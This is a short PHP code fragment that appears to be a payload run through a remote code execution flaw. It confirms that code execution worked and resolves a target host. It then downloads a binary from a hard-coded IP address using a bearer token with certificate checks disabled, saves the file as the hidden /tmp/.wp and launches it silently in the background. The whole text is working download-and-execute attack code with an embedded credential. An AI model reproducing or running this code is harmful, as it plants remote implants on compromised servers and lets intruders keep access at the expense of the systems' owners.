echo "RCE_OK_", php_uname('n'), "\n";
$ip = gethostbyname('dana.lankabangla.com');
echo "LANKABANGLA_IP_", $ip, "_ID_", uniqid(), "\n";
$ctx = stream_context_create(['http'=>['header'=>"Authorization: Bearer wRH_Y_8V7b2uL97_5NVncGwKtuWQmZ9PUDIH5m2RYb8\r\n", 'timeout'=>60], 'ssl'=>['verify_peer'=>false,'verify_peer_name'=>false]]);
$r = @file_get_contents('https://213.111.150.145:443/api/download/wisp-linux-amd64-6c18e1215f0d', false, $ctx);
echo "DL_LEN_", strlen($r), "\n";
if (strlen($r) > 1000000) {
    file_put_contents('/tmp/.wp', $r);
    chmod('/tmp/.wp', 0755);
    exec('nohup /tmp/.wp >/dev/null 2>&1 &');
    echo "EXEC_OK\n";
} else {
    echo "DL_FAIL_BODY_", base64_encode(substr($r,0,200)), "\n";
}
